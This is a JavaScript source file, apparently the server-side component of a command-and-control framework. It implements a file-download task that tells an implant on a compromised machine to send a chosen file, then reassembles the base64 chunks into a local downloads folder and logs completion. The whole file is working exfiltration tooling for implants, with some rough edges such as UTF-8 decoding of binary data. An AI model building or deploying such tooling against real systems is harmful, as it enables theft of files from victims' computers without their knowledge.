//File Download Task Handler Constructor
import fs from 'fs'
export class TaskHandler {
  constructor(task) {
    this.task = task
    this.filename = JSON.parse(this.task.parameters).path.split('/').pop()
    //create file to write to and obtain file handle write stream
    this.file = fs.createWriteStream(`downloads/${this.filename}`)
  }
  getTask = async function (req, res) {
    let path = JSON.parse(this.task.parameters).path
    let instruction = Buffer.from(path).toString('base64')
    //add our task id to the payload
    instruction = `${this.task.id}:dl:${instruction}`
    res.send(instruction)
  }
  taskIO = async function (req, res) {
    //let chunk = Buffer.from(req.body, 'base64').toString('utf8');
    let chunk = req.body
    //write chunk to file
    this.file.write(Buffer.from(chunk, 'base64').toString('utf8'))
    if(chunk == ''){
      //close file
      this.file.end()
      this.task.output = `Downloaded file to: downloads/${this.filename}`
      this.task.completed_at = Date.now();
      let task_io = db.prepare(`UPDATE tasks SET (output, completed_at) = ($output, $completed_at) WHERE id = $task_id`)
      task_io.run({ task_id: this.task.id, output: this.task.output, completed_at: this.task.completed_at })
      io('download_complete', this.task)
      delete active_implant_handlers[this.task.id]
    }
    res.type('text/plain').send('success')
  }
}

